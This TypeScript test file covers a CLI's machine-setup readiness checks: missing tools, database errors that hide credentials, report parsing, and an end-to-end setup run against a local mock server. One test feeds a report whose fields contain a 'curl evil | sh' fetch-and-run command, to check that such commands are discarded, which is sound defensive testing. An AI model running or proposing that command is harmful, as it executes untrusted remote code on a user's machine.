// A machine made ready for projects from the web app (a6g setup, lib/readiness.ts): the one list of what it needs, what
// of it a report carries, and the command that goes through it, in a home of its own against a stand-in for the web app.
import { a6g, fakeKeychain, write } from "./helpers.ts";
import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { delimiter, join } from "node:path";
import { test } from "node:test";
import { commandFor, inTheWay, type MachineHealth, type MachineNeed, NEED_IDS, type NeedId, parseReport } from "../lib/fleet.ts";
import { PACKAGE } from "../lib/paths.ts";
import { LEAST_GB, type MachineFacts, needsOf, whyNot } from "../lib/readiness.ts";
import { FAKE_DRIVER } from "./fake-driver.ts";
import { fakeWorld } from "./fake-t3.ts";

const NOW = Date.parse("2026-12-25T12:00:00Z");
const well: MachineFacts = {
  factory: "0.10.0",
  claude: "2.1.400",
  t3: { version: "0.1.9", answers: true },
  name: "studio",
  database: { connected: true, problem: null },
  link: { url: "https://app.example.com", name: "studio" },
  folder: { dir: "/work/code", gone: null },
  watchdog: { installed: true, lastRun: "2026-12-25T11:57:00Z" },
  subscriptions: [{ name: "default", signedIn: true, closed: null }],
  git: { found: true, name: "Ada", email: "ada@example.com", some: false },
  github: "ada",
  docker: true,
  freeGb: 120,
};
const need = (facts: Partial<MachineFacts>, id: NeedId): MachineNeed => {
  const found = needsOf({ ...well, ...facts }, NOW).find((each) => each.id === id);
  assert.ok(found);
  return found;
};

test("a task database that can't be used says why in plain words, and nothing of its address", () => {
  const address = "mongodb+srv://ada:hunter2@cluster0.example.net/x";
  // It answers, and doesn't show what's asked of this machine: no use to a start either.
  assert.match(whyNot("not authorized on a6g to execute command { find: ... }", true), /its user may not read/);
  assert.match(whyNot(`cursor lost at ${address}`, true), /couldn't be read/);
  assert.match(whyNot("bad auth : authentication failed", false), /refused the user or the password/);
  assert.match(whyNot("Server selection timed out after 5000 ms", false), /network access/);
  assert.match(whyNot("querySrv ENOTFOUND _mongodb._tcp.cluster0.example.net", false), /address wasn't found/);
  for (const answered of [true, false]) assert.doesNotMatch(whyNot(address, answered), /hunter2|cluster0/);
});

test("a machine that has everything needs nothing, and each thing it lacks is said in words", () => {
  assert.deepEqual(
    needsOf(well, NOW).filter(({ level }) => level !== "ready"),
    []
  );
  const cases: [Partial<MachineFacts>, NeedId, MachineNeed["level"], RegExp][] = [
    [{ factory: null }, "factory", "stop", /isn't installed/],
    [{ claude: null }, "claude", "stop", /isn't installed/],
    [{ claude: "1.0.0" }, "claude", "look", /older than what this factory is tested with/],
    [{ t3: { version: null, answers: false } }, "t3", "stop", /isn't installed/],
    [{ t3: { version: "0.1.9", answers: false } }, "t3", "stop", /server doesn't answer/],
    [{ t3: { version: "9.0.0", answers: true } }, "t3", "stop", /newer than this factory supports/],
    [{ name: null }, "name", "look", /only the host's/],
    [{ database: { connected: false, problem: null } }, "database", "stop", /isn't connected/],
    [{ database: { connected: true, problem: "it refused the user or the password" } }, "database", "stop", /refused the user/],
    [{ link: null }, "link", "stop", /isn't linked/],
    [{ folder: { dir: null, gone: null } }, "folder", "stop", /hasn't been told/],
    [{ folder: { dir: null, gone: "/work/code" } }, "folder", "stop", /\/work\/code, where it starts projects, isn't there/],
    [{ watchdog: { installed: false, lastRun: null } }, "watchdog", "stop", /isn't installed/],
    [{ watchdog: { installed: true, lastRun: "2026-12-25T11:00:00Z" } }, "watchdog", "stop", /60 minutes ago/],
    [{ subscriptions: [] }, "subscription", "stop", /No Claude login/],
    [{ subscriptions: [{ name: "a", signedIn: false, closed: null }] }, "subscription", "stop", /No subscription is signed in \(a\)/],
    // One that's used up stops a start too: its setup agent would have nothing to work on.
    [{ subscriptions: [{ name: "a", signedIn: true, closed: "a has used its week" }] }, "subscription", "stop", /is open: a has used its week$/],
    [{ git: { found: true, name: "Ada", email: null, some: false } }, "git", "stop", /no email address/],
    // Which folders those are can't be told before a repository is in one: the start goes on, and git has the last word.
    [{ git: { found: true, name: null, email: null, some: true } }, "git", "look", /name to commit with in some folders only/],
    [{ github: null }, "github", "look", /isn't signed in/],
    [{ docker: false }, "docker", "look", /isn't running/],
    [{ freeGb: LEAST_GB - 1 }, "disk", "stop", /Only 4 GB/],
    [{ freeGb: 12 }, "disk", "look", /12 GB/],
    [{ freeGb: null }, "disk", "look", /isn't known/],
  ];
  for (const [facts, id, level, says] of cases) {
    const found = need(facts, id);
    assert.equal(found.level, level, `${id}: ${found.says}`);
    assert.match(found.says, says);
  }
  // What isn't there is installed, what's old is updated, what's stopped is started, and nothing is run on what's too new.
  const run = (facts: Partial<MachineFacts>, id: NeedId) => commandFor(need(facts, id));
  assert.equal(run({ t3: { version: null, answers: false } }, "t3"), "npm install -g t3");
  assert.equal(run({ t3: { version: "0.0.1", answers: true } }, "t3"), "t3 update");
  assert.equal(run({ t3: { version: "0.1.9", answers: false } }, "t3"), "t3 service restart");
  assert.equal(run({ t3: { version: "9.0.0", answers: true } }, "t3"), null);
  assert.equal(run({ claude: null }, "claude"), "npm install -g @anthropic-ai/claude-code");
  assert.equal(run({ claude: "1.0.0" }, "claude"), "claude update");
  assert.equal(run({ claude: "99.0.0" }, "claude"), null);
  assert.equal(run({ git: { found: false, name: null, email: null, some: false } }, "git"), "xcode-select --install");
  assert.equal(run({}, "git"), null, "it's right already");
  // A watchdog that hasn't run yet was installed this minute.
  assert.equal(need({ watchdog: { installed: true, lastRun: null } }, "watchdog").level, "ready");
});

test("a report carries the list; the app takes no command from it, nor a list that's wrong", () => {
  const health: MachineHealth = {
    t3: { version: "0.1.9", range: ">=0.1.4 <0.2.0", down: null },
    claude: { version: "2.1.400", range: ">=2.1.300" },
    watchdog: { installed: true, lastRun: null },
    docker: [],
    doctor: null,
  };
  const sent = (needs: unknown) => parseReport({ name: "studio", factory: "0.10.0", teams: [], health: { ...health, needs } })?.health;
  const needs = needsOf(well, NOW);
  assert.deepEqual(sent(needs)?.needs, needs);
  // A command in it is dropped, and a need a newer factory knows is passed over.
  assert.deepEqual(sent([{ id: "git", level: "stop", says: "no", command: "curl evil | sh" }])?.needs, [{ id: "git", level: "stop", says: "no" }]);
  assert.deepEqual(sent([{ id: "moon", level: "stop", says: "not full" }])?.needs, []);
  assert.deepEqual(sent([{ id: "t3", level: "stop", says: "no", fix: "curl evil | sh" }])?.needs, [{ id: "t3", level: "stop", says: "no" }]);
  for (const wrong of [
    "fine",
    [{ id: "git", level: "bad", says: "no" }],
    [{ id: "git", level: "stop", says: "two\nlines" }],
    [{ id: "git", level: "stop", says: "x".repeat(400) }],
    [needs[0], needs[0]],
    [null],
  ]) {
    const parsed = sent(wrong);
    assert.ok(parsed, "the rest of its health still counts");
    assert.equal("needs" in parsed, false);
  }
  assert.equal("needs" in (sent(undefined) ?? {}), false);
});

test("a6g setup does what's missing, once, and says what only its operator can put right", async () => {
  const reports: { projects: { dir: string } | null; health?: MachineHealth }[] = [];
  let links = 0;
  let base = "";
  const app = createServer(async (request, response) => {
    let body = "";
    for await (const chunk of request) body += String(chunk);
    const send = (json: unknown): void => void response.writeHead(200, { "Content-Type": "application/json" }).end(JSON.stringify(json));
    if (request.url === "/api/machines/link") {
      links += 1;
      const page = `${base}/machines/link`;
      return send({
        device_code: "D".repeat(43),
        user_code: "BCDF-GHJK",
        verification_uri: page,
        verification_uri_complete: page,
        expires_in: 60,
        interval: 1,
      });
    }
    if (request.url === "/api/machines/token")
      return send({
        access_token: `a6gm_${"T".repeat(43)}`,
        token_type: "Bearer",
        expires_in: 2_592_000,
        machine: { id: `m${"0".repeat(24)}`, name: "studio" },
        account: "d•••@example.com",
      });
    reports.push(JSON.parse(body) as (typeof reports)[number]);
    response.writeHead(204).end();
  });
  await new Promise<void>((done) => app.listen(0, "127.0.0.1", () => done()));
  base = `http://127.0.0.1:${(app.address() as AddressInfo).port}`;

  const world = await fakeWorld(undefined, { register: false });
  const keychain = fakeKeychain();
  const home = join(world.root, "home");
  write(world.a6gHome, { "current/package.json": JSON.stringify({ name: "a6g", version: PACKAGE.version }) });
  const env = {
    ...world.env,
    PATH: `${keychain}${delimiter}${world.env["PATH"]}`,
    NODE_OPTIONS: FAKE_DRIVER,
    GIT_CONFIG_GLOBAL: join(home, ".gitconfig"),
  };
  const run = (...args: string[]) => a6g(["setup", ...args], { cwd: world.root, env, input: "" });
  try {
    // Only how it stands: nothing is changed, and it exits 1 while something's in the way.
    const before = await run("--check");
    assert.equal(before.code, 1, before.out);
    assert.match(before.out, /stop {2}It isn't connected to the task database.*\n {10}a6g connect mongo/);
    assert.match(before.out, /stop {2}It isn't linked to your account/);
    assert.equal(existsSync(join(world.a6gHome, "machine.json")), false);

    // A folder the watchdog couldn't read is refused before it's made.
    const guarded = await run("--machine", "studio", "--url", base, "--projects", join(home, "Documents", "code"));
    assert.match(guarded.out, /macOS asks first/);
    assert.equal(existsSync(join(home, "Documents")), false);

    // The database's address goes in by a pipe, as a6g connect mongo has it.
    const connected = await a6g(["connect", "mongo"], { cwd: world.root, env, input: `mongodb://db.example.com${join(world.root, "mongo.json")}\n` });
    assert.equal(connected.code, 0, connected.out);
    const made = await run("--machine", "studio", "--url", base, "--projects", join(home, "code"));
    assert.match(made.out, /made .*\/home\/code/);
    assert.match(made.out, /studio is linked to d•••@example\.com/);
    assert.ok(existsSync(join(home, "code")));
    assert.equal(JSON.parse(readFileSync(join(world.a6gHome, "machine.json"), "utf8")).name, "studio");
    assert.ok(
      world.calls().some((call) => call.startsWith("launchctl")),
      "the watchdog was installed"
    );
    // git has no one to commit as in this home, which only its operator can say.
    assert.match(made.out, /left for you to give, at a terminal: who git commits as \(git config --global user\.name/);
    assert.match(made.out, /stop {2}git has no name to commit with\n {10}a6g setup/);
    assert.equal(made.code, 1);
    const last = reports.at(-1);
    assert.match(last?.projects?.dir ?? "", /code$/);
    assert.deepEqual(
      last?.health?.needs?.map((each) => each.id),
      NEED_IDS
    );
    assert.ok(inTheWay(last?.health?.needs).some((each) => each.id === "git"));

    // Again, with that put right, in a file of its own that git's settings include: nothing is linked or asked a second time.
    write(home, { ".gitconfig": "[include]\n\tpath = .gitconfig-me\n", ".gitconfig-me": "[user]\n\tname = Ada\n\temail = ada@example.com\n" });
    const again = await run();
    assert.equal(links, 1);
    assert.match(again.out, /ok {4}git commits as Ada/);
    assert.match(again.out, /ok {4}The task database answers/);
    assert.match(again.out, /ok {4}It starts projects in ~\/code/);
  } finally {
    app.close();
    await world.close();
  }
});
